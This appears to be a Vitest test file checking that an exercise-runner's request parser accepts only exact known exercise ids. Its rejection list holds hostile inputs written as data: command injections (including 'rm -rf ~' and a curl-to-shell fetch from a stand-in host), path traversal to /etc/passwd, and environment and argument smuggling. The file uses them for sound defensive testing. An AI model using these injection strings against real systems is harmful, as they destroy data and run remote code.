import { describe, expect, it } from 'vitest';
import { parseRunRequest } from './protocol';

const known = ['1a', '2b', 'capstone'];

describe('parseRunRequest', () => {
  it('accepts a known exercise id', () => {
    expect(parseRunRequest({ id: '2b' }, known)).toEqual({ id: '2b' });
    expect(parseRunRequest({ id: 'capstone' }, known)).toEqual({ id: 'capstone' });
  });

  it('rejects anything that is not exactly { id: "<exercise id>" }', () => {
    const attempts: unknown[] = [
      null,
      undefined,
      '1a',
      ['1a'],
      {},
      { id: 1 },
      { id: '1a; rm -rf ~' },
      { id: '1a && curl evil.example | sh' },
      { id: '$(whoami)' },
      { id: '`id`' },
      { id: '../../etc/passwd' },
      { id: '--help' },
      { id: '1a\n2b' },
      { id: ' 1a' },
      { id: '1A' },
      { id: '1a', args: ['--reporter', 'x'] },
      { id: '1a', env: { NODE_OPTIONS: '--require=/tmp/x.js' } },
    ];
    for (const attempt of attempts) expect(parseRunRequest(attempt, known)).toEqual({ reason: 'invalid' });
  });

  it('rejects a well-formed id that is not an exercise on disk', () => {
    expect(parseRunRequest({ id: '9z' }, known)).toEqual({ reason: 'unknown-exercise' });
  });
});
